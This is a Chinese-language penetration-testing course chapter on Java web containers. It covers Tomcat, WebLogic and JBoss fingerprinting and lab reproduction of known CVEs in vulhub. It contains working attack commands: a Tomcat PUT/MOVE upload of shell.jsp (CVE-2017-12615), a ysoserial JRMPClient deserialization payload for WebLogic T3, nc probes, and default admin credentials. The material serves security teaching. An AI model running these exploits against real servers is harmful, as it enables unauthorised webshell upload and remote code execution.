容器
========================================

本节导学
----------------------------------------
学完这一节，你能从一个 HTTP 响应头判断目标跑的是哪个容器、版本落在哪一段，能说清 Tomcat 的请求处理链路在哪一环把请求交给 Servlet，也能按 CVE 编号在本地靶场复现一次容器级漏洞。
前置知识：HTTP 请求与响应结构、Servlet 生命周期（见 ``language/java/framework``）、目录枚举与指纹识别的基本操作。
工作中它出现在：打点阶段确定攻击面、判断某个 CVE 是否适配目标版本、以及写报告时解释"为什么这条路能通"。

原理
----------------------------------------
Java 容器是把"HTTP 请求"翻译成"Java 方法调用"的那一层。类比快递分拣中心：门口收件（Connector）、按地址分到片区（Host）、再分到具体收件人（Context 与 Wrapper），最后交给人签收（你的 Servlet）。

拆开看只有两部分。
- Connector：监听端口、解析 HTTP、把请求包装成 ``HttpServletRequest``
- Container：管理 Servlet 的生命周期与映射，Tomcat 里叫 Catalina

因果链：容器必须解析大量外部输入（URL、头、参数、上传体、序列化流）→ 每一处解析都是一次信任转换 → 解析器写错或默认配置过宽，外部输入就能变成文件写入、类加载或反序列化 → 于是容器本身成了攻击面，而不只是"跑应用的地方"。

常见容器的处理差异
----------------------------------------
- Tomcat：轻量，中小系统与开发调试场景最常见，默认端口 8080，管理台在 ``/manager``
- WebLogic：Oracle 的商业 Application Server，基于 Java EE，支持 EJB、JSP、Servlet、JMS、JDBC，暴露 T3 与 IIOP 协议
- JBoss：基于 J2EE，核心服务不含支持 servlet/JSP 的 Web 容器，常与 Tomcat 或 Jetty 绑定使用
- Jetty：开源 servlet 容器，嵌入式场景用得多
- GlassFish / Resin / WebSphere：同类产品，判断方法一致

Tomcat 的请求处理流程
----------------------------------------
- 客户端访问 Web 服务器，发送 HTTP 请求
- Web 服务器收到请求后，传递给 Servlet 容器
- Servlet 容器加载 Servlet，产生实例后把请求与响应对象传给它
- Servlet 实例用请求对象取出客户端信息，做相应处理
- Servlet 实例把结果通过响应对象发回客户端，容器确保响应正确送出并把控制权还给 Web 服务器

容器由一系列可配置组件构成，核心是 Catalina Servlet 容器，它是其它组件的顶层容器。判断一个 Tomcat 是否配置外露，看三处：``server.xml`` 的 Connector 绑定地址、``webapps`` 目录内容、``conf/tomcat-users.xml`` 里的管理账号。

分类与判断
----------------------------------------
按判断目标分，判据是你手上有什么信息。
- 只看响应头：``Server: Apache-Coyote/1.1`` 指向 Tomcat，``Server: Jetty`` 指向 Jetty，WebLogic 常回 ``Server: WebLogic``
- 看报错页：Tomcat 的 404 页带版本号；WebLogic 的报错页有明显的控制台风格
- 看默认路径：``/manager/html`` 是 Tomcat，``/console/login/LoginForm.jsp`` 是 WebLogic，``/invoker/`` 是 JBoss
- 看协议：1099 与 T3 指向 WebLogic，8009 指向 Tomcat 的 AJP

按漏洞类型分，判据是解析器。
- 文件写入/上传：PUT 方法、JSP 上传、日志写入
- 反序列化：T3、XMLDecoder、``/invoker/readonly``
- 路径穿越与源码泄露：静态资源处理器、``..;/`` 一类解析差异
- 认证绕过：管理台路径规范化差异

前置知识速查
----------------------------------------
- 指纹：``curl -sI http://TARGET:PORT/``，重点看 ``Server``、``X-Powered-By``
- 默认口令：Tomcat 管理台常见 ``tomcat/tomcat``、``admin/admin``\ （靶场里才有意义）
- AJP：8009 端口，Ghostcat（CVE-2020-1938）就是这条路的代表
- T3 指纹：``printf 't3 9.2.3.0\n\n' | nc TARGET PORT``，有 ``HELO`` 说明 T3 开着
- 目录枚举：``ffuf -u http://TARGET:PORT/FUZZ -w WORDLIST -t THREADS``

环境准备
----------------------------------------
- vulhub 起 Tomcat 8.5 与 CVE-2017-12615 环境，端口用 PORT 占位
- vulhub 起 WebLogic 10.3.6（CVE-2020-14882 或 CVE-2019-2725）
- 一个 JBoss 环境，验证 ``/invoker/readonly`` 是否存在
- 代理与抓包：Burp 或 mitmproxy，用来改方法与路径

第一步：先做容器指纹
----------------------------------------
::

    curl -sI http://TARGET:PORT/
    curl -s http://TARGET:PORT/no-such-page | grep -oE '(Apache Tomcat|WebLogic|JBoss|Jetty)[^<]*'

    # AJP 与 T3 各探一次
    nc -nv TARGET 8009
    printf 't3 9.2.3.0\n\n' | nc -w 3 TARGET 7001

应看到：响应头里出现 ``Apache-Coyote`` 或 404 页里出现 ``Apache Tomcat/8.5.x``；T3 返回以 ``HELO:`` 开头的一段文本。拿到版本号就立刻去对 CVE，不要继续盲扫。

第二步：确认默认面
----------------------------------------
::

    ffuf -u http://TARGET:PORT/FUZZ -w WORDLIST -t THREADS -mc 200,302,401,403
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:PORT/manager/html
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:PORT/invoker/readonly

应看到：``/manager/html`` 返回 401 或 200，说明管理台存在；``/invoker/readonly`` 返回 200，对应 JBoss 反序列化面。两项都是 404 说明默认路径已被裁剪，转向应用自身的入口。

第三步：复现一个文件写入（Tomcat PUT）
----------------------------------------
::

    # 前提：DefaultServlet 的 readonly 被设为 false，方法允许 PUT
    curl -X PUT "http://TARGET:PORT/shell.jsp/" \
         -H 'Content-Type: text/plain' --data-binary @PAYLOAD

    # 也可以把 PUT 换成 MOVE 触发解析差异
    curl -X PUT "http://TARGET:PORT/a.jsp/" --data-binary @PAYLOAD
    curl -X MOVE -H 'Destination: http://TARGET:PORT/a.jsp' http://TARGET:PORT/a.jsp/

应看到：请求返回 201 或 204；随后 ``GET /a.jsp`` 返回执行结果而不是源码。若返回 403，是 ``readonly`` 默认为 true；返回 404，是该版本已修复路径处理。

第四步：复现一个反序列化
----------------------------------------
::

    # JBoss：/invoker/readonly 存在即可能存在反序列化
    curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:PORT/invoker/readonly

    # WebLogic：T3 载荷走 ysoserial 或公开 PoC
    java -jar ysoserial.jar JRMPClient "TARGET_IP:PORT" > t3.bin

应看到：JBoss 返回 200 且有序列化异常堆栈；WebLogic 侧监听端能收到 JRMP 握手。判读以"目标是否反序列化了你发的流"为准，而不是看 HTTP 状态码。

第五步：判断影响范围
----------------------------------------
::

    # 确认容器版本与补丁级别
    curl -s http://TARGET:PORT/ | grep -oE 'Apache Tomcat/[0-9.]+'
    # WebLogic 用控制台或 T3 HELO 里的版本串核对

应看到：版本号能对上公开公告里的"受影响版本"区间。对不上就换 CVE，不要硬套。

验证与判读
----------------------------------------
- 成功：文件被写入并可访问，或目标反序列化了你的载荷，两条都是硬证据
- 只有指纹：只能证明容器类型，不能证明可利用
- 401/403：说明入口存在但被鉴权挡住，记录为"存在但需口令"
- 失败时先查三件事：容器版本是否在受影响区间、默认组件是否被裁剪、请求是否被前置 WAF 改写

常见坑
----------------------------------------
- 现象：``Server`` 头被改成了通用值。原因：反向代理或安全加固覆盖了响应头，改用报错页判断。
- 现象：PUT 返回 403。原因：``readonly`` 为 true，这是默认值。
- 现象：CVE 复现脚本报 404。原因：靶场路径与脚本里的路径不一致，按容器版本核对。
- 现象：本地成功线上失败。原因：线上前面有 Nginx 或 WAF，方法被过滤。
- 现象：T3 探不通却认定 WebLogic。原因：只开了 HTTP 通道，T3 被关闭，需转换思路。

练习
----------------------------------------
1. 用响应头与报错页各判断一个容器及其版本，写出你的判断依据
2. 在 vulhub 上复现 CVE-2017-12615，记录成功的必要条件
3. 对比 Tomcat 与 Jetty 的默认错误页差异，总结三条可用的指纹特征
4. 对一台只开 7001 的目标，说明你会按什么顺序验证 T3 与 IIOP
5. 组合题：目标容器版本在受影响区间但默认组件全被裁剪，设计一条从应用入口切入的路径

小结
----------------------------------------
原理：容器把 HTTP 解析成 Java 调用，每一处解析都是信任转换点。
判据：指纹定组件、版本定区间、默认路径定入口，三者齐了才有结论。
动作：先指纹与版本，再枚举默认面，最后按 CVE 的影响区间复现或放弃。

历史 CVE 清单
----------------------------------------
Tomcat：
- CVE-2020-1938（AJP 文件读取与包含，Ghostcat）；CVE-2019-0232（Windows 下 CGI 远程代码执行）；CVE-2017-12615（PUT 任意文件写入）
- 早期编号：CVE-2013-2067、CVE-2012-4534、CVE-2012-4431、CVE-2012-3546、CVE-2012-3544、CVE-2012-2733、CVE-2011-3375、CVE-2011-3190、CVE-2008-2938

WebLogic：
- CVE-2019-2725（wls-wsat 反序列化 RCE）；CVE-2019-2618；CVE-2018-2894（任意文件上传）；CVE-2017-10271（XMLDecoder 反序列化）
- T3 反序列化系：CVE-2018-2893、CVE-2018-2628、CVE-2018-3245、CVE-2018-3191、CVE-2017-3248、CVE-2016-3510、CVE-2015-4852
- 同类编号：CVE-2019-2658、CVE-2019-2650、CVE-2019-2649、CVE-2019-2648、CVE-2019-2647、CVE-2019-2646、CVE-2019-2645、CVE-2019-2615、CVE-2019-2568、CVE-2018-3252、CVE-2018-3248、CVE-2018-3201、CVE-2018-3197、CVE-2018-1258

JBoss：
- CVE-2017-12149（访问 ``/invoker/readonly`` 有响应即有反序列化漏洞）

参考链接
----------------------------------------
- `Apache Tomcat 安全页 <https://tomcat.apache.org/security.html>`_
- `Oracle Critical Patch Updates <https://www.oracle.com/security-alerts/>`_
- `vulhub <https://github.com/vulhub/vulhub>`_
- `CVE 检索 <https://www.cve.org/>`_
